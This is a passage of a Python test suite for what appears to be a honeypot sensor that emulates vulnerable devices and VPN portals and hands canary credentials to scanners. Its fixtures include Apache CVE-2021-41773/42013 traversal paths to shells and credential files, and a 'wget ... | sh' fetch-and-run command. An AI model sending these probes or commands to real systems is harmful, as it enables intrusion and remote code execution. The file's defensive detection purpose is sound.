    assert last["onvifPayloadUrls"] == ["http://203.0.113.9/wget.sh"]
    assert {"wget", "busybox"} <= set(last["onvifDownloaders"])


async def test_onvif_plain_envelope_logs_no_payload_fields(flux_client):
    resp = await flux_client.post(
        "/onvif/device",
        data=(
            '<?xml version="1.0" ?><s:Envelope '
            'xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>'
            '<tds:GetDeviceInformation xmlns:tds="http://www.onvif.org/ver10/device/wsdl"/>'
            "</s:Body></s:Envelope>"
        ),
        headers={"Content-Type": "application/soap+xml"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert "onvifPayloadUrls" not in last


async def test_soho_router_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "SOHO_ROUTER_ENABLED", False)
    resp = await flux_client.get("/boaform/admin/formLogin")
    assert resp.status == 404
    assert _log_entries(flux_client.log_path)[-1]["result"] == "not-handled"


# ---------------------------------------------------------------------------
# Apache mod_cgi traversal RCE (CVE-2021-41773 / CVE-2021-42013)
# ---------------------------------------------------------------------------

def test_cgi_traversal_rce_enabled_by_default():
    assert tbenv.CGI_TRAVERSAL_RCE_ENABLED


def test_cgi_traversal_rce_matches_observed_probe_shapes():
    """Single-encoded (41773), double-encoded (42013), `usr/` prefixed, and
    non-`/cgi-bin/` alias directories all resolve to a shell interpreter."""
    for target in [
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh",
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
        "/cgi-bin/.%2E/.%2E/bin/sh",
        "/cgi-bin/%2e%2e/%2e%2e/bin/sh",
        "/cgi-bin/%252e%252e/%252e%252e/bin/sh",
        "/icons/.%2e/.%2e/usr/bin/bash",
        "/cgi-bin/.%2e/.%2e/bin/dash",
        "/cgi-bin/.%2e/.%2e/bin/busybox",
        "/cgi-bin/.%2e/.%2e/bin/sh?x=1",
    ]:
        assert tbenv.is_cgi_traversal_rce_target(target), target


def test_cgi_traversal_rce_does_not_match_file_reads():
    """File-read variants of the same CVE keep flowing through
    normalisation into the canary trap table, which answers them with
    credential material — claiming them here would serve shell output
    instead."""
    for target in [
        "/cgi-bin/.%2e/%2e%2e/%2e%2e/etc/hosts",
        "/cgi-bin/%252e%252e/%252e%252e/root/%2eaws/credentials",
        "/cgi-bin/%252e%252e/%252e%252e/var/www/html/%2eenv",
        "/cgi-bin/.%2e/.%2e/etc/passwd",
    ]:
        assert not tbenv.is_cgi_traversal_rce_target(target), target


def test_cgi_traversal_rce_non_match():
    for target in [
        "", "/", "/bin/sh", "/cgi-bin/index.php", "/cgi-bin/bin/sh",
        # One traversal segment is not the CVE shape.
        "/cgi-bin/.%2e/bin/sh",
        # Traversal that lands somewhere other than an interpreter.
        "/cgi-bin/.%2e/.%2e/bin/shell.php",
    ]:
        assert not tbenv.is_cgi_traversal_rce_target(target), target


def test_cgi_traversal_command_extraction_strips_cgi_preamble():
    body = b"echo Content-Type: text/plain; echo; wget http://198.51.100.9/a -O- | sh"
    assert tbenv.extract_cgi_traversal_command(body) == "wget http://198.51.100.9/a -O- | sh"


def test_cgi_traversal_command_extraction_variants():
    # Case and spacing vary between PoC copies.
    assert tbenv.extract_cgi_traversal_command(
        b"echo content-type:text/plain;echo;id",
    ) == "id"
    # No preamble at all — the whole body is the command.
    assert tbenv.extract_cgi_traversal_command(b"uname -a") == "uname -a"
    # Empty body is a bare probe, not a command.
    assert tbenv.extract_cgi_traversal_command(b"") == ""
    assert tbenv.extract_cgi_traversal_command(
        b"echo Content-Type: text/plain; echo;",
    ) == ""


# --- Exception detail in the `error` log field ---


def test_exc_detail_names_message_less_exceptions():
    """A timeout carries no message, so `str(exc)` alone logs an empty
    string and the telemetry can't tell a timeout from a reset."""
    import asyncio as _asyncio

    assert tbenv._exc_detail(_asyncio.TimeoutError()) == "TimeoutError"
    assert tbenv._exc_detail(ValueError()) == "ValueError"


def test_exc_detail_keeps_the_message_when_there_is_one():
    assert tbenv._exc_detail(ValueError("bad json")) == "ValueError: bad json"


async def test_canary_issuance_timeout_logs_a_usable_error(flux_client, monkeypatch):
    """Regression: issuance failures were logging `error: ""`, which made
    every issuance failure on a canary path indistinguishable from every
    other. The client sees the generic 404; the log keeps the detail."""
    import asyncio as _asyncio

    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")

    async def _timeout(*args, **kwargs):
        raise _asyncio.TimeoutError()

    monkeypatch.setattr(tbenv, "issue_credentials", _timeout)

    resp = await flux_client.get("/.env", headers={"X-Forwarded-For": "203.0.113.90"})
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "tracebit-error"
    assert entry["error"] == "TimeoutError"


# --- Canary-issuance failure must not fingerprint the sensor ---------------
#
# A single upstream blip used to make every canary-backed trap answer
# `502 upstream credential issue failed` at once. The status was unusual for
# those paths and the body literal appears on no real web server, so the
# pair was a fleet-wide-unique fingerprint. These tests pin the property
# that the client-visible failure is indistinguishable from an absent path,
# while the log keeps the per-trap detail.

_CREDENTIAL_TRAP_PROBES = [
    ("/.env", "tracebit-error"),
    ("/.git/HEAD", "fake-git-error"),
    ("/ecs/task-credentials", "cloud-imds-ecs-credentials-error"),
    ("/.aws/credentials", None),
    ("/backup.tar.gz", None),
]


@pytest.mark.parametrize("path,expected_result", _CREDENTIAL_TRAP_PROBES)
async def test_issuance_failure_is_indistinguishable_from_a_missing_path(
    flux_client, monkeypatch, path, expected_result,
):
    """Every canary-backed trap answers exactly what an unrouted path answers."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "FAKE_GIT_ENABLED", True)
    monkeypatch.setattr(tbenv, "CLOUD_IMDS_ENABLED", True)
    monkeypatch.setattr(tbenv, "BACKUP_ARCHIVE_ENABLED", True)
    tbenv._FAKE_GIT_CACHE.clear()

    async def _fail(*_a, **_kw):
        return None

    async def _raise(*_a, **_kw):
        raise asyncio.TimeoutError()

    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fail)
    monkeypatch.setattr(tbenv, "issue_credentials", _raise)

    # Baseline: a path no trap claims.
    baseline = await flux_client.get(
        "/definitely-not-a-trap-path-9f3a", headers={"X-Forwarded-For": "203.0.113.91"},
    )
    baseline_body = await baseline.read()
    assert baseline.status == 404

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.91"})
    body = await resp.read()

    assert resp.status == baseline.status, f"{path} is distinguishable by status"
    assert body == baseline_body, f"{path} is distinguishable by body"
    assert b"upstream credential issue failed" not in body
    assert b"render error" not in body

    if expected_result is not None:
        results = [e.get("result") for e in _log_entries(flux_client.log_path)]
        assert expected_result in results, f"{path} lost its telemetry tag"


async def test_render_failure_is_also_indistinguishable(flux_client, monkeypatch):
    """A renderer bug used to leak `502 render error`. It must look absent too."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")

    async def _ok(*_a, **_kw):
        return {"aws": {"access_key_id": "AKIAEXAMPLE", "secret_access_key": "s3cr3t"}}

    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _ok)

    import dataclasses

    trap = tbenv.find_canary_trap("/.aws/credentials")
    assert trap is not None

    def _boom(_response):
        raise RuntimeError("renderer bug")

    # CanaryTrap is a frozen dataclass, so swap the lookup rather than the field.
    broken = dataclasses.replace(trap, render=_boom)
    monkeypatch.setattr(tbenv, "find_canary_trap", lambda _path: broken)

    resp = await flux_client.get(
        "/.aws/credentials", headers={"X-Forwarded-For": "203.0.113.92"},
    )
    body = await resp.read()
    assert resp.status == 404
    assert body == b"not found\n"
    assert b"render error" not in body

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"].endswith("-render-error")
    assert entry["status"] == 404


def test_no_handler_emits_a_distinctive_failure_literal():
    """Guard against a new trap reintroducing a fingerprinting error body."""
    source = pathlib.Path(tbenv.__file__).read_text()
    body_line = 'body=b"upstream credential issue failed'
    assert source.count(body_line) == 0
    assert source.count('body=b"render error') == 0


# --- Edge-appliance portal variant coverage --------------------------------
#
# The portal traps are the highest-yield family flux runs, but each one
# matched an exact-path table that had drifted from what scanners actually
# request. These pin the variants that were falling through to a 404.

def test_sonicwall_portal_paths_match():
    """The portal is step 1 of the chain; only the /api/sonicos/* steps
    were listed, so a fingerprint-first scanner 404'd before reaching it."""
    for path in [
        "/auth.html",
        "/sonicui/7/sslvpn-portal/",
        "/sonicui/7/login/",
        "/cgi-bin/welcome",
        "/cgi-bin/sslvpnclient",
    ]:
        assert tbenv.is_sonicwall_path(path), f"expected match: {path}"


def test_sonicwall_api_chain_still_matches():
    for path in ["/api/sonicos/is-sslvpn-enabled", "/api/sonicos/auth", "/api/sonicos/tfa"]:
        assert tbenv.is_sonicwall_path(path), f"expected match: {path}"


async def test_sonicwall_portal_serves_html_and_points_at_the_api_chain(flux_client):
    resp = await flux_client.get(
        "/sonicui/7/sslvpn-portal/", headers={"X-Forwarded-For": "203.0.113.60"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/html")
    body = (await resp.read()).decode()
    # The form target is itself a trap path, so following it continues the chain.
    assert 'action="/api/sonicos/auth"' in body
    assert tbenv.is_sonicwall_path("/api/sonicos/auth")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "sonicwall-portal"
    assert entry["status"] == 200


async def test_sonicwall_portal_session_cookie_is_per_hit_unique(flux_client):
    seen = set()
    for i in range(3):
        resp = await flux_client.get(
            "/auth.html", headers={"X-Forwarded-For": f"203.0.113.6{i}"},
        )
        cookie = resp.headers.get("Set-Cookie", "")
        assert cookie.startswith("swap=")
        seen.add(cookie)
    assert len(seen) == 3, "session cookie must never be a fixed literal"


async def test_sonicwall_api_chain_still_serves_json(flux_client):
    resp = await flux_client.get(
        "/api/sonicos/is-sslvpn-enabled", headers={"X-Forwarded-For": "203.0.113.64"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("application/json")


async def test_ivanti_numbered_realm_is_logged(flux_client):
    """The realm token a source enumerates is the actor-discriminating bit."""
    resp = await flux_client.get(
        "/dana-na/auth/url_3/welcome.cgi", headers={"X-Forwarded-For": "203.0.113.65"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ivanti-welcome"
    assert entry["ivantiRealm"] == "3"


async def test_ivanti_bare_index_serves_the_welcome_page(flux_client):
    resp = await flux_client.get(
        "/dana-na/", headers={"X-Forwarded-For": "203.0.113.66"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ivanti-index"
    assert "ivantiRealm" not in entry


def test_sophos_portal_variants_match():
    for path in ["/EndUserPortal.jsp", "/userportal/Controller"]:
        assert tbenv.is_sophos_vpn_path(path), f"expected match: {path}"


def test_citrix_logonpoint_variants_match():
    for path in [
        "/logon/LogonPoint/index.html",
        "/logon/LogonPoint/custom.html",
        "/logon/LogonPoint/tmindex.html",
    ]:
        assert tbenv.is_citrix_gateway_path(path), f"expected match: {path}"


# Matching the path is only half the contract. Several of these handlers
# dispatch again internally and defensively 404 anything they have no branch
# for, so a path can be in the table and still answer 404 -- which is exactly
# what a live probe caught for the two Citrix LogonPoint variants after the
# predicate-only tests above passed. Assert the actual response for every
# path this change added.
_ADDED_PORTAL_PATHS = [
    # SonicWall portal
    ("/auth.html", "sonicwall-portal"),
    ("/sonicui/7/sslvpn-portal/", "sonicwall-portal"),
    ("/sonicui/7/login/", "sonicwall-portal"),
    ("/cgi-bin/welcome", "sonicwall-portal"),
    ("/cgi-bin/sslvpnclient", "sonicwall-portal"),
    # Ivanti index + realms
    ("/dana-na", "ivanti-index"),
    ("/dana-na/", "ivanti-index"),
    ("/dana-na/auth/url_1/welcome.cgi", "ivanti-welcome"),
    ("/dana-na/auth/url_2/welcome.cgi", "ivanti-welcome"),
    ("/dana-na/auth/url_7/welcome.cgi", "ivanti-welcome"),
    ("/dana-na/auth/url_corp-vpn/welcome.cgi", "ivanti-welcome"),
    # Sophos
    ("/EndUserPortal.jsp", "sophos-vpn-login"),
    ("/userportal/Controller", "sophos-vpn-login"),
    # Citrix LogonPoint themed entry pages
    ("/logon/LogonPoint/custom.html", "citrix-logonpoint"),
    ("/logon/LogonPoint/tmindex.html", "citrix-logonpoint"),
]


@pytest.mark.parametrize("path,expected_result", _ADDED_PORTAL_PATHS)
async def test_added_portal_paths_actually_answer_200(flux_client, path, expected_result):
    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.70"})
    assert resp.status == 200, f"{path} still falls through to 404"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == expected_result, f"{path} -> {entry['result']}"
    assert entry["status"] == 200


@pytest.mark.parametrize("path", [p for p, _ in _ADDED_PORTAL_PATHS])
async def test_added_portal_paths_never_log_a_miss_or_not_handled(flux_client, path):
    """The failure mode these guard against is a path that matches its trap
    but hits the handler's defensive 404 branch."""
    await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.71"})
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] != "not-handled"
    assert not str(entry["result"]).endswith("-miss"), (
        f"{path} matched its trap but fell into the handler's defensive 404"
    )


def test_portal_expansion_does_not_swallow_unrelated_paths():
    """`/auth.html` and `/cgi-bin/welcome` are generic enough to be worth
    pinning: nothing adjacent should start matching the SonicWall trap."""
    for path in [
        "/auth", "/authorize", "/auth.php", "/oauth.html",
        "/cgi-bin/", "/cgi-bin/welcome.cgi", "/cgi-bin/luci",
        "/sonicui/", "/sonicui/7/", "/logon/LogonPoint/", "/userportal/",
    ]:
        assert not tbenv.is_sonicwall_path(path), f"unexpected sonicwall match: {path}"


def test_append_log_writes_each_record_in_one_syscall(tmp_path, monkeypatch):
    """One record must be exactly one write(). Buffered text-mode writes
    split a record across syscalls, and because a second appender can be
    running against the same path (restart overlap), two split writes
    interleave into a spliced line that is not valid JSON. Downstream
    readers drop such lines silently, so the telemetry loss — including
    canary-issuance records — is invisible."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 0)
    writes = []
    real_write = os.write
    def _counting_write(fd, data):
        writes.append(data)
        return real_write(fd, data)
    monkeypatch.setattr(os, "write", _counting_write)
    # Padded well past the 8 KiB text-buffer size that used to force a
    # mid-record flush.
    tbenv.append_log({"result": "not-handled", "pad": "x" * 40000})
    assert len(writes) == 1
    assert writes[0].endswith(b"\n")
    assert json.loads(log_path.read_text())["pad"] == "x" * 40000


def test_append_log_opens_append_only(tmp_path, monkeypatch):
    """O_APPEND is what makes the single write atomic against other
    appenders; a seek-then-write would reintroduce the splice."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 0)
    seen = []
    real_os_open = os.open
    def _record_open(path, flags, *args, **kwargs):
        if str(path) == str(log_path):
            seen.append(flags)
        return real_os_open(path, flags, *args, **kwargs)
    monkeypatch.setattr(os, "open", _record_open)
    tbenv.append_log({"result": "not-handled"})
    assert seen and all(f & os.O_APPEND for f in seen)


def test_append_log_interleaved_writers_keep_lines_parseable(tmp_path, monkeypatch):
    """Records from two writers may land in any order, but no line may
    ever contain a fragment of another record."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 0)
    for i in range(50):
        tbenv.append_log({"result": "not-handled", "seq": i, "pad": "y" * 9000})
    lines = log_path.read_text().splitlines()
    assert len(lines) == 50
    assert sorted(json.loads(line)["seq"] for line in lines) == list(range(50))


def test_append_log_drops_unserialisable_payload(tmp_path, monkeypatch):
    """A bad value must not propagate out of the request handler."""
    log_path = tmp_path / "env-canary.jsonl"
    monkeypatch.setattr(tbenv, "LOG_PATH", log_path)
    monkeypatch.setattr(tbenv, "LOG_MAX_BYTES", 0)
    tbenv.append_log({"result": "not-handled", "bad": object()})
    assert not log_path.exists() or log_path.read_text() == ""


@pytest.mark.asyncio
async def test_env_handler_shares_the_canary_cache(monkeypatch, aiohttp_client, tmp_path):
    """A read burst on `/.env` must cost one upstream issuance, not N.

    `/.env` is reachable from the high-fan-out read primitives — the
    `php://filter` wrapper and the `/@fs/` resolver both resolve to this
    handler — so one client can drive hundreds of reads through it in a
    couple of minutes. `_send_env()` predates the shared canary cache and
    issued directly, so those bursts raced into the upstream API, which
    rate-limited them; the failures then surfaced to the client as plain
    404s, concentrated on the clients reading the most.
    """
    monkeypatch.setattr(tbenv, "LOG_PATH", tmp_path / "env-canary.jsonl")
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_CANARY_CACHE", {})
    monkeypatch.setattr(tbenv, "_CANARY_INFLIGHT", {})
    monkeypatch.setattr(tbenv, "_CANARY_LOCK", None)

    issue_calls = 0

    async def _issue(*a, **kw):
        nonlocal issue_calls
        issue_calls += 1
        await asyncio.sleep(0.01)
        return {"aws": {"awsAccessKeyId": f"AKIAFAKE{issue_calls:04d}",
                        "awsSecretAccessKey": "s" * 40}}

    monkeypatch.setattr(tbenv, "issue_credentials", _issue)
    client = await aiohttp_client(tbenv.create_app())

    responses = await asyncio.gather(*[
        client.get("/.env", headers={"X-Forwarded-For": "198.51.100.7"})
        for _ in range(25)
    ])
    assert all(r.status == 200 for r in responses), (
        "a burst must not produce failures — the rate-correlated 404 is both "
        "a lost canary and a tell, since no real server answers the same "
        "file with 200 or 404 depending on how fast it is asked"
    )
    assert issue_calls == 1, f"expected 1 upstream issuance for the burst, got {issue_calls}"

    bodies = [await r.read() for r in responses]
    assert all(b == bodies[0] for b in bodies), "one client must see one consistent secret"


@pytest.mark.asyncio
@pytest.mark.parametrize("spelling", ["/.env", "/.ENV", "/.Env", "/.EnV"])
async def test_env_answers_regardless_of_case(
    monkeypatch, aiohttp_client, tmp_path, spelling,
):
    """`/.env` answers whatever case it is asked in.

    Every other credential trap here already folds case — `/.AWS/credentials`,
    `/.GIT/config`, `/.SVN/entries`, `/WP-CONFIG.PHP`, `/ID_RSA`, and even the
    `/.ENV.PRODUCTION` variant — and the `/@fs/` traversal walk folds case on
    its way to this very file. The bare route was the one exception, because
    its dispatch is the last branch before the catch-all 404 and compared the
    raw path. So the headline trap was the only one a capitalised spelling
    could walk past, and it did: uppercase and mixed-case requests for it turn
    up in deployment logs.
    """
    monkeypatch.setattr(tbenv, "LOG_PATH", tmp_path / "env-canary.jsonl")
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_CANARY_CACHE", {})
    monkeypatch.setattr(tbenv, "_CANARY_INFLIGHT", {})
    monkeypatch.setattr(tbenv, "_CANARY_LOCK", None)
    monkeypatch.setattr(tbenv, "issue_credentials", _fake_canary)

    client = await aiohttp_client(tbenv.create_app())
    resp = await client.get(spelling, headers={"X-Forwarded-For": "198.51.100.61"})

    assert resp.status == 200, f"{spelling} must reach the canary handler"
    assert b"AKIAFAKEEXAMPLE01" in await resp.read(), (
        f"{spelling} must carry the same canary payload as the lowercase route"
    )


@pytest.mark.asyncio
async def test_env_case_variants_are_not_swallowed_by_the_tarpit(
    monkeypatch, aiohttp_client, tmp_path,
):
    """A capitalised `/.env` reaches the canary handler, not the tarpit.

    `is_tarpit_path()` runs ahead of the `/.env` dispatch, so folding case in
    only one of the two would move the defect rather than fix it: the request
    would stop 404ing and start draining down the redirect chain instead,
    which still costs the canary the trap exists to place.
    """
    monkeypatch.setattr(tbenv, "LOG_PATH", tmp_path / "env-canary.jsonl")
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_CANARY_CACHE", {})
    monkeypatch.setattr(tbenv, "_CANARY_INFLIGHT", {})
    monkeypatch.setattr(tbenv, "_CANARY_LOCK", None)
    monkeypatch.setattr(tbenv, "issue_credentials", _fake_canary)

    assert not tbenv.is_tarpit_path("/.ENV")
    assert not tbenv.is_tarpit_path("/.Env")
    # The invariant this fix introduces: case never changes the routing
    # decision. `/x/.env` has no dedicated trap entry so it is tarpit-bound,
    # and its capitalised spelling must be too (it was not, before);
    # `/app/.env` does have one, so both spellings stay exempt.
    for probe in ("/x/.env", "/app/.env", "/.env.local", "/mailer/.env"):
        assert tbenv.is_tarpit_path(probe) == tbenv.is_tarpit_path(probe.upper()), (
            f"{probe} and {probe.upper()} must route the same way"
        )
    assert tbenv.is_tarpit_path("/x/.ENV"), "unclaimed prefixed spellings stay tarpit-bound"

    client = await aiohttp_client(tbenv.create_app())
    resp = await client.get(
        "/.ENV", headers={"X-Forwarded-For": "198.51.100.62"},
        allow_redirects=False,
    )
    assert resp.status == 200, "must be the canary answer, not a tarpit redirect"


@pytest.mark.asyncio
async def test_env_handler_separates_clients(monkeypatch, aiohttp_client, tmp_path):
    """The cache is per-IP: two clients must not be served the same
    credential, or a replay could not be attributed to who took it."""
    monkeypatch.setattr(tbenv, "LOG_PATH", tmp_path / "env-canary.jsonl")
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_CANARY_CACHE", {})
    monkeypatch.setattr(tbenv, "_CANARY_INFLIGHT", {})
    monkeypatch.setattr(tbenv, "_CANARY_LOCK", None)

    issue_calls = 0

    async def _issue(*a, **kw):
        nonlocal issue_calls
        issue_calls += 1
        return {"aws": {"awsAccessKeyId": f"AKIAFAKE{issue_calls:04d}",
                        "awsSecretAccessKey": "s" * 40}}

    monkeypatch.setattr(tbenv, "issue_credentials", _issue)
    client = await aiohttp_client(tbenv.create_app())

    a = await (await client.get("/.env", headers={"X-Forwarded-For": "198.51.100.8"})).read()
    b = await (await client.get("/.env", headers={"X-Forwarded-For": "198.51.100.9"})).read()
    assert a != b
    assert issue_calls == 2
